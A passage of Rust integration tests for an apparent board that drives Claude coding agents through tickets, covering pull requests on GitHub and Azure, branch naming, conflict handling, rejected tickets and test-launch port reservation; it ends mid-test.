    let (p, r, _) = crate::agentprs_tests::github_project(h, server, false).await;
    h.set_board(&p.id, |s| s.action = "pr".into());
    server.on(
        "POST",
        "/repos/acme/demo/pulls",
        201,
        json!({
            "number": 12, "html_url": "https://github.com/acme/demo/pull/12", "title": "t",
            "state": "open", "draft": false, "head": {"ref": "ticket/dem-1"}, "base": {"ref": "main"},
        }),
    );
    (p, r)
}

/// What the board asked GitHub to open.
fn pull_asked(server: &crate::integrations::fake::FakeServer) -> Value {
    server
        .writes()
        .into_iter()
        .find(|w| w.path() == "/repos/acme/demo/pulls")
        .expect("the pull request asked of GitHub")
        .json()
}

#[tokio::test]
async fn a_pull_request_is_opened_by_the_api_with_the_criteria() {
    let h = harness("tk-pr-api");
    let server = crate::integrations::fake::FakeServer::start().await;
    let (p, _) = github_board(&h, &server).await;
    h.set_board(&p.id, |s| s.draft = true);
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.outcome.as_deref()),
        (Column::Pr, Some("⇡ PR #12 → main")),
        "{:?}",
        t.blocked
    );
    assert_eq!(
        t.outcome_url.as_deref(),
        Some("https://github.com/acme/demo/pull/12")
    );
    let sent = pull_asked(&server);
    assert_eq!(sent["title"], "feat: travail du faux claude [DEM-1]");
    assert_eq!(sent["draft"], true);
    assert_eq!(
        sent["body"],
        "Ce qui a été fait :\n- Fichier dem-1.txt écrit\n- Boucle 1 faite\n\nCritères :\n- [x] Implémentation conforme au ticket\n- [x] Tests verts"
    );
    // The page is not opened as well.
    assert!(!h.events.lock().iter().any(|e| e["type"] == "openUrl"));
}

#[tokio::test]
async fn a_pull_request_and_its_commit_are_written_in_the_language_of_the_texts_for_claude() {
    let h = harness("tk-pr-api-en");
    let server = crate::integrations::fake::FakeServer::start().await;
    let (p, _) = github_board(&h, &server).await;
    h.set_settings(|s| s.claude_language = "en".into());
    let (t, _) = reviewed(&h, &p.id, "File [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let done = h.ticket(&t.id);
    assert_eq!(
        done.outcome.as_deref(),
        Some("⇡ PR #12 → main"),
        "{:?}",
        done.blocked
    );
    let sent = pull_asked(&server);
    // The title is the commit message Haiku wrote when it was asked in English (the fake says it).
    assert_eq!(sent["title"], "feat: work of the fake claude (en) [DEM-1]");
    let body = sent["body"].as_str().unwrap();
    assert!(
        body.starts_with("What was done:\n- ") && body.contains("\n\nCriteria:\n- [x] "),
        "{body}"
    );
    assert!(!body.contains("Ce qui a été fait") && !body.contains("Critères"));
}

#[tokio::test]
async fn an_imported_ticket_gets_an_agent_and_a_branch_named_after_its_source_key() {
    let h = harness("tk-name-external");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let mut ids = Vec::new();
    for title in [
        "Corriger la connexion",
        "Corriger la connexion",
        "Autre chose",
    ] {
        ids.push(
            h.core
                .ticket_create(&p.id, draft(title, &[], 5))
                .await
                .unwrap()
                .id,
        );
    }
    // The first two come from Jira with the same key and title: the second's names are taken.
    for id in &ids[..2] {
        h.core
            .edit_ticket(id, |x| {
                x.external = Some(ExternalRef {
                    service: Service::JIRA,
                    id: "PROJ-123".into(),
                    key: "PROJ-123".into(),
                    ..Default::default()
                });
                Ok(())
            })
            .unwrap();
    }
    for id in &ids {
        h.core.ticket_start(id).unwrap();
        h.core.schedule_now().await;
        h.wait_ticket(id, "ticket with an agent", |t| t.agent_id.is_some())
            .await;
    }
    let names: Vec<(String, String)> = ids
        .iter()
        .map(|id| {
            let a = h.agent_of(id);
            (a.name, a.worktree.unwrap().branch)
        })
        .collect();
    assert_eq!(
        names[0],
        (
            "proj-123-corriger-la-connexion".into(),
            "ticket/proj-123-corriger-la-connexion".into()
        )
    );
    assert_eq!(
        names[1],
        (
            "proj-123-corriger-la-connexion-2".into(),
            "ticket/proj-123-corriger-la-connexion-2".into()
        )
    );
    // A ticket of Escouade's own keeps its key; a ticket already launched keeps its names when
    // its source key changes.
    assert_eq!(
        names[2],
        ("dem-3-autre-chose".into(), "ticket/dem-3".into())
    );
    h.core
        .edit_ticket(&ids[0], |x| {
            x.external.as_mut().unwrap().key = "PROJ-999".into();
            Ok(())
        })
        .unwrap();
    let a = h.agent_of(&ids[0]);
    assert_eq!(a.name, "proj-123-corriger-la-connexion");
}

/// A ticket imported from Azure Boards's work item 42.
fn from_azure_boards(h: &Harness, id: &str) {
    h.core
        .edit_ticket(id, |x| {
            x.external = Some(ExternalRef {
                service: Service::AZURE,
                id: "42".into(),
                key: "#42".into(),
                container: "acme/Web Shop".into(),
                ..Default::default()
            });
            Ok(())
        })
        .unwrap();
}

#[tokio::test]
async fn a_github_pull_request_names_the_azure_boards_work_item_it_fixes() {
    let h = harness("tk-pr-gh-ab");
    let server = crate::integrations::fake::FakeServer::start().await;
    let (p, _) = github_board(&h, &server).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    from_azure_boards(&h, &t.id);
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(h.ticket(&t.id).outcome.as_deref(), Some("⇡ PR #12 → main"));
    let body = pull_asked(&server)["body"].as_str().unwrap().to_string();
    assert!(body.ends_with("- [x] Tests verts\n\nFixes AB#42"), "{body}");
}

/// On Azure Repos, the board opens the pull request with the Azure DevOps account, its work item
/// linked; Azure refusing it, the branch is pushed only.
#[tokio::test]
async fn an_azure_repos_pull_request_is_opened_with_its_work_item() {
    let h = harness("tk-pr-azure");
    let server = crate::integrations::fake::FakeServer::start().await;
    let org = "/tfs/acme";
    server.on(
        "GET",
        &format!("{org}/_apis/connectionData"),
        200,
        json!({ "authenticatedUser": { "id": "u-ada", "descriptor": "Microsoft.IdentityModel.Claims.ClaimsIdentity;ada", "providerDisplayName": "Ada Lovelace" } }),
    );
    h.core
        .forge_connect(crate::forge::connect::ForgeForm {
            kind: "azure".into(),
            url: format!("{}{org}", server.url),
            token: "pat".into(),
            ..Default::default()
        })
        .await
        .unwrap();
    let (p, r) = h.project(false).await;
    let bare = h.dir.join("remote.git");
    git(
        &h.dir,
        &[
            "init",
            "-q",
            "--bare",
            "-b",
            "main",
            &bare.to_string_lossy(),
        ],
    );
    let url = format!("{}{org}/Web%20Shop/_git/web", server.url);
    git(&r, &["remote", "add", "origin", &url]);
    let rule = format!(
        "url.{}.insteadOf",
        bare.to_string_lossy().replace('\\', "/")
    );
    git(&r, &["config", &rule, &url]);
    git(&r, &["push", "-qu", "origin", "main"]);
    *h.core.gh.write() = Some(fake_gh());
    h.set_board(&p.id, |s| {
        s.action = "pr".into();
        s.draft = true;
    });
    let at = format!("{org}/Web%20Shop/_apis/git/repositories/web/pullrequests");
    let mut made: Value = serde_json::from_str(include_str!(
        "../../tests/fixtures/forges/azure/pull-request.json"
    ))
    .unwrap();
    made["pullRequestId"] = json!(31);
    made["sourceRefName"] = json!("refs/heads/ticket/dem-1");
    server.on("POST", &at, 201, made);
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    from_azure_boards(&h, &t.id);
    h.core.ticket_approve(&t.id).await.unwrap();
    let done = h.ticket(&t.id);
    assert_eq!(
        done.outcome.as_deref(),
        Some("⇡ PR #31 → main"),
        "{:?}",
        done.blocked
    );
    assert!(
        done.outcome_url.as_deref().unwrap_or("").contains("31"),
        "{:?}",
        done.outcome_url
    );
    let sent = server
        .writes()
        .into_iter()
        .find(|w| w.path() == at)
        .expect("the pull request asked of Azure")
        .json();
    assert_eq!(sent["workItemRefs"], json!([{ "id": "42" }]));
    assert_eq!(sent["isDraft"], true);
    assert_eq!(sent["sourceRefName"], "refs/heads/ticket/dem-1");
    assert_eq!(sent["targetRefName"], "refs/heads/main");
    assert!(sent["description"]
        .as_str()
        .unwrap()
        .contains("- [x] Tests verts"));
    assert!(gh_calls(&wt).is_empty());
    assert_eq!(git(&bare, &["show", "ticket/dem-1:dem-1.txt"]), "Boucle 1");

    assert_eq!(done.column, Column::Pr);
    // Refused: its page opens, to finish it there.
    server.on(
        "POST",
        &at,
        400,
        json!({ "message": "TF401179: An active pull request already exists." }),
    );
    let (u, _) = reviewed(&h, &p.id, "Autre [ok]").await;
    h.core.ticket_approve(&u.id).await.unwrap();
    assert_eq!(
        h.ticket(&u.id).outcome.as_deref(),
        Some("⇡ ticket/dem-2 poussée · PR à finaliser")
    );
}

#[tokio::test]
async fn a_pull_request_to_another_host_than_github_is_left_to_open_there() {
    let h = harness("tk-pr-other");
    let (p, r) = h.project(false).await;
    let bare = h.dir.join("remote.git");
    git(
        &h.dir,
        &[
            "init",
            "-q",
            "--bare",
            "-b",
            "main",
            &bare.to_string_lossy(),
        ],
    );
    git(&r, &["remote", "add", "origin", &bare.to_string_lossy()]);
    *h.core.gh.write() = Some(fake_gh());
    h.set_board(&p.id, |s| s.action = "pr".into());
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        t.outcome.as_deref(),
        Some("⇡ ticket/dem-1 poussée · PR à ouvrir sur ton hébergeur"),
        "{:?}",
        t.blocked
    );
    assert_eq!(t.outcome_url, None);
    assert_eq!(git(&bare, &["show", "ticket/dem-1:dem-1.txt"]), "Boucle 1");
    assert!(gh_calls(&wt).is_empty());
}

#[tokio::test]
async fn a_push_without_remote_leaves_the_ticket_to_test_with_why() {
    let h = harness("tk-push-none");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.action = "push".into());
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.step.as_deref(), t.blocked.as_deref()),
        (
            Column::Review,
            None,
            Some("Aucun dépôt distant n'est configuré pour ce dépôt.")
        )
    );
    assert!(!h.agent(t.agent_id.as_deref().unwrap()).archived);
}

#[tokio::test]
async fn a_copied_file_the_agent_committed_is_neither_pushed_nor_proposed() {
    for action in ["push", "pr"] {
        let h = harness(&format!("tk-env-{action}"));
        let (p, r) = h.project(false).await;
        ignore(&r, ".env");
        std::fs::write(r.join(".env"), "SECRET=1\n").unwrap();
        let bare = github_remote(&h, &r);
        *h.core.gh.write() = Some(fake_gh());
        h.set_board(&p.id, |s| s.action = action.into());
        let (t, wt) = reviewed(&h, &p.id, "Fichier [ok] [commite]").await;
        h.core.ticket_approve(&t.id).await.unwrap();
        let t = h.ticket(&t.id);
        assert_eq!(
            (t.column, t.blocked.as_deref()),
            (
                Column::Review,
                Some(".env copié du projet est commité dans la branche")
            ),
            "{action}"
        );
        assert_eq!(branches_of(&bare), "main", "{action}");
        assert!(gh_calls(&wt).is_empty(), "{action}");
    }
}

/// A ticket to test whose change of src/app.ts conflicts with one committed on main meanwhile.
pub(crate) async fn conflicting(h: &Harness, project_id: &str, r: &Path) -> (Ticket, PathBuf) {
    let (t, wt) = reviewed(h, project_id, "Conflit [ok]").await;
    std::fs::write(wt.join("src").join("app.ts"), "const a = 2;\n").unwrap();
    commit_change(r, "const a = 3;\n", "main change");
    (t, wt)
}

#[tokio::test]
async fn a_conflict_asks_what_to_do_and_leaves_the_project_clean() {
    let h = harness("tk-conflict-ask");
    let (p, r) = h.project(false).await;
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let c = h.ticket(&t.id);
    assert_eq!(
        (c.column, c.conflict, c.blocked.as_deref(), c.step),
        (Column::Review, true, Some("Conflit avec main"), None)
    );
    assert!(h
        .alerts()
        .iter()
        .any(|a| a.ends_with("DEM-1 bloqué : Conflit avec main")));
    assert_eq!(git(&r, &["status", "--porcelain"]), "");
    assert_eq!(
        std::fs::read_to_string(r.join("src").join("app.ts")).unwrap(),
        "const a = 3;\n"
    );
    // Nothing merged into the worktree either: the agent is not asked anything.
    assert_eq!(git(&wt, &["status", "--porcelain"]), "");
    assert!(!h.agent(c.agent_id.as_deref().unwrap()).archived);
    // "Annuler": the block goes, the ticket stays to test.
    h.core.ticket_dismiss(&t.id).unwrap();
    let c = h.ticket(&t.id);
    assert_eq!(
        (c.column, c.conflict, c.blocked),
        (Column::Review, false, None)
    );
}

#[tokio::test]
async fn a_block_is_dismissed_or_handed_to_the_agent_only_on_a_ticket_to_test() {
    let h = harness("tk-dismiss-guard");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Rien", &[], 5))
        .await
        .unwrap();
    for column in [Column::Todo, Column::Doing, Column::Done] {
        h.core
            .edit_ticket(&t.id, |x| {
                x.column = column;
                x.blocked = Some("Erreur : panne".into());
                Ok(())
            })
            .unwrap();
        let e = h.core.ticket_dismiss(&t.id).unwrap_err();
        assert_eq!(
            format!("{e:#}"),
            "Ce ticket n'est pas à tester.",
            "{column:?}"
        );
        let e = h.core.ticket_resolve_conflict(&t.id).await.unwrap_err();
        assert_eq!(
            format!("{e:#}"),
            "Ce ticket n'est pas à tester.",
            "{column:?}"
        );
        let x = h.ticket(&t.id);
        assert_eq!(
            (x.column, x.blocked.as_deref(), x.step),
            (column, Some("Erreur : panne"), None),
            "{column:?}"
        );
    }
}

#[tokio::test]
async fn when_the_agent_resolves_it_gets_the_target_merged_into_its_branch_with_the_conflicts() {
    let h = harness("tk-conflict-agent");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.conflict = "agent".into());
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    let agent = t.agent_id.clone();
    h.core.ticket_approve(&t.id).await.unwrap();
    h.wait_sent(
        &wt,
        "Le merge de main dans ta branche a des conflits sur : src/app.ts. Résous-les, commite le merge, revérifie les critères, puis termine par le bilan.",
    )
    .await;
    assert!(git(&wt, &["diff", "--name-only", "--diff-filter=U"]).contains("src/app.ts"));
    let c = h.ticket(&t.id);
    assert_ne!(c.column, Column::Done);
    // Loop 1 again, its second loop all the same.
    assert_eq!(
        (c.agent_id, c.iteration, c.loops, c.conflict),
        (agent, 1, 2, false)
    );
    // The project's folder was left as it was.
    assert_eq!(git(&r, &["status", "--porcelain"]), "");
    assert_eq!(git(&r, &["rev-list", "--count", "main"]), "2");
    // Its agent answers with its report: to test again.
    h.wait_ticket(&t.id, "to test again", |t| t.column == Column::Review)
        .await;
}

#[tokio::test]
async fn a_cancelled_conflict_can_still_be_handed_to_the_agent_from_the_card() {
    let h = harness("tk-conflict-later");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.conflict = "abort".into());
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let c = h.ticket(&t.id);
    assert_eq!(
        (c.column, c.conflict, c.blocked.as_deref()),
        (
            Column::Review,
            false,
            Some("Conflit avec main sur : src/app.ts")
        )
    );
    h.core.ticket_resolve_conflict(&t.id).await.unwrap();
    h.wait_sent(
        &wt,
        "Le merge de main dans ta branche a des conflits sur : src/app.ts.",
    )
    .await;
    let c = h.ticket(&t.id);
    assert_eq!((c.blocked, c.step, c.iteration), (None, None, 1));
}

#[tokio::test]
async fn a_conflict_is_not_handed_to_the_agent_while_a_validation_runs() {
    let h = harness("tk-conflict-busy");
    let (p, r) = h.project(false).await;
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert!(h.ticket(&t.id).conflict);
    // "Réessayer" runs meanwhile (its tests, its commit…).
    h.core
        .edit_ticket(&t.id, |x| {
            x.step = Some("Tests…".into());
            Ok(())
        })
        .unwrap();
    let e = h.core.ticket_resolve_conflict(&t.id).await.unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "La validation de ce ticket est déjà en cours."
    );
    // Nothing merged into its worktree, nothing sent.
    assert_eq!(git(&wt, &["status", "--porcelain"]), "");
    assert!(
        !h.stdin_messages(&wt).iter().any(|m| m["message"]["content"]
            .as_str()
            .unwrap_or_default()
            .starts_with("Le merge"))
    );
    let c = h.ticket(&t.id);
    assert_eq!(
        (c.column, c.step.as_deref()),
        (Column::Review, Some("Tests…"))
    );
}

#[tokio::test]
async fn a_conflict_is_not_handed_to_an_agent_at_work() {
    let h = harness("tk-conflict-agent-busy");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.conflict = "abort".into());
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let aid = t.agent_id.clone().unwrap();
    h.core
        .send_message(&aid, "Encore un détail [lent]".into(), vec![])
        .await
        .unwrap();
    h.wait("its turn running", |h| {
        h.agent(&aid).status == AgentStatus::Running
    })
    .await;
    let e = h.core.ticket_resolve_conflict(&t.id).await.unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "L'agent de ce ticket travaille encore : attends la fin de son tour pour valider."
    );
    // Its files left alone; the ticket as it was.
    assert!(git(&wt, &["diff", "--name-only", "--diff-filter=U"]).is_empty());
    let c = h.ticket(&t.id);
    assert_eq!(
        (c.column, c.step, c.blocked.as_deref()),
        (
            Column::Review,
            None,
            Some("Conflit avec main sur : src/app.ts")
        )
    );
    h.core.interrupt(&aid).await.unwrap();
}

#[tokio::test]
async fn a_merge_into_the_worktree_that_fails_without_conflicts_is_reported_not_sent() {
    let h = harness("tk-conflict-merge-fails");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.conflict = "abort".into());
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    // A change left in the worktree on the file the merge would bring: git refuses to start it.
    std::fs::write(wt.join("src").join("app.ts"), "const a = 9;\n").unwrap();
    let e = h.core.ticket_resolve_conflict(&t.id).await.unwrap_err();
    assert!(format!("{e:#}").contains("src/app.ts"), "{e:#}");
    let c = h.ticket(&t.id);
    assert_eq!(
        (c.column, c.step, c.blocked.as_deref()),
        (
            Column::Review,
            None,
            Some("Conflit avec main sur : src/app.ts")
        )
    );
    assert!(git(&wt, &["diff", "--name-only", "--diff-filter=U"]).is_empty());
    assert_eq!(
        std::fs::read_to_string(wt.join("src").join("app.ts")).unwrap(),
        "const a = 9;\n"
    );
    // The agent is told nothing, "sans conflit" least of all.
    assert!(
        !h.stdin_messages(&wt).iter().any(|m| m["message"]["content"]
            .as_str()
            .unwrap_or_default()
            .contains("main dans ta branche"))
    );
}

#[tokio::test]
async fn a_rejected_ticket_goes_back_to_the_same_agent_with_the_comment() {
    let h = harness("tk-reject");
    let (p, _) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Renvoi [ok]").await;
    let agent = h.ticket(&t.id).agent_id;
    let e = h.core.ticket_reject(&t.id, "  ").await.unwrap_err();
    assert_eq!(format!("{e:#}"), "Dis ce qui ne va pas.");
    assert_eq!(h.ticket(&t.id).column, Column::Review);
    // Not while it is being validated.
    let validation = |step: Option<&str>| {
        let step = step.map(str::to_string);
        h.core
            .edit_ticket(&t.id, |x| {
                x.step = step;
                Ok(())
            })
            .unwrap()
    };
    validation(Some("Tests…"));
    let e = h.core.ticket_reject(&t.id, "trop tôt").await.unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "La validation de ce ticket est déjà en cours."
    );
    assert_eq!(h.ticket(&t.id).column, Column::Review);
    validation(None);
    h.core
        .ticket_reject(&t.id, "le bouton est mal placé")
        .await
        .unwrap();
    h.wait_sent(
        &wt,
        "Retour de test sur DEM-1 : le bouton est mal placé. Corrige, revérifie tous les critères, puis termine par le bilan.",
    )
    .await;
    h.wait_ticket(&t.id, "to test again", |t| t.column == Column::Review)
        .await;
    let back = h.ticket(&t.id);
    // Loop 1 again, its second loop all the same.
    assert_eq!((back.agent_id, back.iteration, back.loops), (agent, 1, 2));
    // Only a ticket to test is sent back.
    h.core.ticket_approve(&t.id).await.unwrap();
    let e = h.core.ticket_reject(&t.id, "encore").await.unwrap_err();
    assert_eq!(format!("{e:#}"), "Ce ticket n'est pas à tester.");
    let done = h.ticket(&t.id);
    assert_eq!(
        (done.column, done.blocked, done.loops),
        (Column::Done, None, 2)
    );
}

#[tokio::test]
async fn a_rejected_ticket_is_sent_back_with_the_comment_in_the_language_of_the_texts_for_claude() {
    let h = harness("tk-reject-en");
    let (p, _) = h.project(false).await;
    h.set_settings(|s| s.claude_language = "en".into());
    let (t, wt) = reviewed(&h, &p.id, "Rework [ok]").await;
    h.core
        .ticket_reject(&t.id, "the button is misplaced.")
        .await
        .unwrap();
    let said = "Test feedback on DEM-1: the button is misplaced. Fix it, check every criterion again, then end with the report.";
    h.wait_sent(&wt, said).await;
    h.wait_ticket(&t.id, "to test again", |t| t.column == Column::Review)
        .await;
    // What the agent read last: the English message, whole, and no French one before it.
    assert_eq!(h.last_sent(&wt), said);
    assert!(!was_sent(&h, &wt, "Retour de test"));
}

/// The agent read a message starting with `start`.
fn was_sent(h: &Harness, dir: &Path, start: &str) -> bool {
    h.stdin_messages(dir).iter().any(|m| {
        m["message"]["content"]
            .as_str()
            .unwrap_or_default()
            .starts_with(start)
    })
}

#[tokio::test]
async fn a_ticket_is_not_sent_back_while_its_agent_works() {
    let h = harness("tk-reject-busy");
    let (p, _) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Renvoi [ok]").await;
    let aid = t.agent_id.clone().unwrap();
    // A chat with its agent under way: its end would be read as the end of the rework.
    h.core
        .send_message(&aid, "Encore un détail [lent]".into(), vec![])
        .await
        .unwrap();
    h.wait("its turn running", |h| {
        h.agent(&aid).status == AgentStatus::Running
    })
    .await;
    let e = h
        .core
        .ticket_reject(&t.id, "le bouton est mal placé")
        .await
        .unwrap_err();
    assert_eq!(
        format!("{e:#}"),
        "L'agent de ce ticket travaille encore : attends la fin de son tour pour le renvoyer."
    );
    let still = h.ticket(&t.id);
    assert_eq!(
        (still.column, still.blocked, still.iteration),
        (Column::Review, None, t.iteration)
    );
    assert!(!was_sent(&h, &wt, "Retour de test"));
    h.core.interrupt(&aid).await.unwrap();
}

#[tokio::test]
async fn a_ticket_that_leaves_while_its_target_is_merged_into_its_worktree_leaves_no_merge_behind()
{
    let h = harness("tk-conflict-left");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.conflict = "abort".into());
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    h.set_board(&p.id, |s| s.autopilot = false);
    // src/app.ts merges through a driver that says it started, waits for the go of this test,
    // then leaves a conflict.
    let (started, go) = (h.dir.join("started"), h.dir.join("go"));
    let slash = |p: &Path| p.to_string_lossy().replace('\\', "/");
    let driver = format!(
        "node -e \"const fs = require('fs'); fs.writeFileSync('{}', ''); const t = setInterval(() => {{ if (fs.existsSync('{}')) {{ clearInterval(t); process.exitCode = 1; }} }}, 20)\"",
        slash(&started),
        slash(&go)
    );
    git(&r, &["config", "merge.attente.driver", &driver]);
    std::fs::write(wt.join(".gitattributes"), "src/app.ts merge=attente\n").unwrap();
    let aid = t.agent_id.clone().unwrap();
    let meanwhile = async {
        h.wait("the merge under way", |_| started.exists()).await;
        // Its agent archived meanwhile: the ticket goes back to do.
        h.core.archive_agent(&aid, true).await.unwrap();
        std::fs::write(&go, "").unwrap();
    };
    let (resolved, ()) = tokio::join!(h.core.ticket_resolve_conflict(&t.id), meanwhile);
    assert_eq!(
        format!("{:#}", resolved.unwrap_err()),
        "Ce ticket a changé pendant sa validation."
    );
    assert_eq!(h.ticket(&t.id).column, Column::Todo);
    // Its worktree as it was: no merge left half done, its conflicts with it.
    assert_eq!(git(&wt, &["status", "--porcelain"]), "?? .gitattributes");
    assert_eq!(
        std::fs::read_to_string(wt.join("src").join("app.ts")).unwrap(),
        "const a = 2;\n"
    );
    assert!(!was_sent(&h, &wt, "Le merge de main"));
}

#[tokio::test]
async fn a_ticket_with_nothing_beyond_its_target_is_done_neither_pushed_nor_proposed() {
    for action in ["push", "pr"] {
        let h = harness(&format!("tk-nothing-{action}"));
        let (p, r) = h.project(false).await;
        let bare = github_remote(&h, &r);
        *h.core.gh.write() = Some(fake_gh());
        h.set_board(&p.id, |s| s.action = action.into());
        let (t, wt) = reviewed(&h, &p.id, "Rien à changer [ok] [rien]").await;
        h.core.ticket_approve(&t.id).await.unwrap();
        let t = h.ticket(&t.id);
        assert_eq!(
            (t.column, t.outcome.as_deref(), t.blocked.as_deref()),
            (Column::Done, Some("∅ Aucune modification"), None),
            "{action}"
        );
        assert_eq!(branches_of(&bare), "main", "{action}");
        assert!(gh_calls(&wt).is_empty(), "{action}");
        assert!(h.agent(t.agent_id.as_deref().unwrap()).archived, "{action}");
        // Nothing worth keeping on its branch: it goes with the worktree.
        assert!(!wt.exists() && !has_branch(&r, "ticket/dem-1"), "{action}");
    }
}

#[tokio::test]
async fn when_the_agent_resolves_a_rebase_conflict_it_is_asked_to_rebase_itself() {
    let h = harness("tk-conflict-agent-rebase");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.strategy = "rebase".into();
        s.conflict = "agent".into();
    });
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    h.wait_sent(
        &wt,
        "Rebase ta branche sur main et résous ses conflits, puis revérifie les critères et termine par le bilan.",
    )
    .await;
    // The app ran nothing in the worktree: no merge, no rebase, the branch as it was.
    assert_eq!(git(&wt, &["status", "--porcelain"]), "");
    assert_eq!(
        git(&wt, &["rev-parse", "--abbrev-ref", "HEAD"]),
        "ticket/dem-1"
    );
    assert_eq!(git(&r, &["rev-list", "--count", "ticket/dem-1..main"]), "1");
    assert!(!was_sent(&h, &wt, "Le merge de main"));
    let c = h.ticket(&t.id);
    assert_eq!((c.iteration, c.conflict, c.step), (1, false, None));
    assert_ne!(c.column, Column::Done);
}

#[tokio::test]
async fn a_target_that_no_longer_conflicts_is_merged_into_the_branch_and_the_agent_told_so() {
    let h = harness("tk-conflict-gone");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.conflict = "abort".into());
    let (t, wt) = conflicting(&h, &p.id, &r).await;
    h.core.ticket_approve(&t.id).await.unwrap();
    assert!(h.ticket(&t.id).blocked.is_some());
    // The target comes round to the ticket's change meanwhile.
    commit_change(&r, "const a = 2;\n", "main agrees");
    let seen = h.events.lock().len();
    h.core.ticket_resolve_conflict(&t.id).await.unwrap();
    h.wait_sent(
        &wt,
        "J'ai mergé main dans ta branche, sans conflit. Revérifie les critères, puis termine par le bilan.",
    )
    .await;
    // Merged into its branch, by a merge commit; nothing left to resolve.
    assert_eq!(git(&r, &["rev-list", "--count", "ticket/dem-1..main"]), "0");
    assert_eq!(
        git(
            &r,
            &["rev-list", "--count", "--merges", "main..ticket/dem-1"]
        ),
        "1"
    );
    assert_eq!(git(&wt, &["status", "--porcelain"]), "");
    // Back "En cours", loop 1, unblocked (its report then brings it to test again).
    let doing = h.events.lock()[seen..].iter().any(|e| {
        e["type"] == "ticket"
            && e["ticket"]["id"] == t.id.as_str()
            && e["ticket"]["column"] == "doing"
            && e["ticket"]["iteration"] == 1
            && e["ticket"]["blocked"].is_null()
    });
    assert!(doing);
}

// ---------- test launches ----------

#[tokio::test]
async fn preparing_a_launch_reserves_ports_and_keeps_the_recipe_the_agent_answers() {
    let h = harness("tk-prepare");
    let (p, _) = h.project(true).await;
    let a = h.core.create_agent(&p.id, None).await.unwrap().meta;
    let b = h.core.create_agent(&p.id, None).await.unwrap().meta;
    h.core.agent_prepare_launch(&a.id).await.unwrap();
    h.core.agent_prepare_launch(&b.id).await.unwrap();
    let (pa, pb) = (
        h.agent(&a.id).port_base.unwrap(),
        h.agent(&b.id).port_base.unwrap(),
    );
    assert!(pa >= 4100 && pa % 10 == 0 && pb != pa);
    let dir = PathBuf::from(&a.cwd);
    h.wait_sent(
        &dir,
        &format!(
            "Prépare le lancement de test de ce worktree. Ports réservés : {pa} à {}",
            pa + 9
        ),
    )
    .await;
    // Its answer is kept as its recipe; a step runs in the worktree with the ports.
    h.wait("recipe", |h| h.agent(&a.id).recipe.is_some()).await;
    approve_current(&h, &a.id);
    let spec = h.core.test_run_spec(&a.id, "run", 0).unwrap();
    assert_eq!(spec.command, "node serveur.js");
    assert_eq!(
        Path::new(&spec.cwd).canonicalize().unwrap(),
        dir.canonicalize().unwrap()
    );
    assert!(spec
        .env
        .contains(&("ESCOUADE_PORT_BASE".to_string(), pa.to_string())));
    assert!(spec
        .env
        .contains(&("ESCOUADE_PORT_END".to_string(), (pa + 9).to_string())));
    // Asked again, it keeps its block.
    h.core.agent_prepare_launch(&a.id).await.unwrap();
    assert_eq!(h.agent(&a.id).port_base, Some(pa));
    // An agent without a worktree has no test launch.
    h.core
        .update_project(Project {
            worktree_per_agent: false,
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let plain = h.core.create_agent(&p.id, None).await.unwrap().meta;
    assert!(h.core.agent_prepare_launch(&plain.id).await.is_err());
    assert_eq!(h.agent(&plain.id).port_base, None);
}

#[tokio::test]
async fn an_agent_asked_in_english_to_prepare_its_launch_answers_with_its_recipe_all_the_same() {
    let h = harness("tk-prepare-en");
    let (p, _) = h.project(true).await;
    h.set_settings(|s| s.claude_language = "en".into());
    let a = h.core.create_agent(&p.id, None).await.unwrap().meta;
    h.core.agent_prepare_launch(&a.id).await.unwrap();
    let base = h.agent(&a.id).port_base.unwrap();
    h.wait_sent(
        Path::new(&a.cwd),
        &format!(
            "Prepare the test launch of this worktree. Ports reserved: {base} to {}",
            base + 9
        ),
    )
    .await;
    h.wait("recipe", |h| h.agent(&a.id).recipe.is_some()).await;
    // The fake agent's own answer (not the example of the request, which a reply quoting it
    // would carry).
    let recipe = h.agent(&a.id).recipe.unwrap();
    assert_eq!(
        (
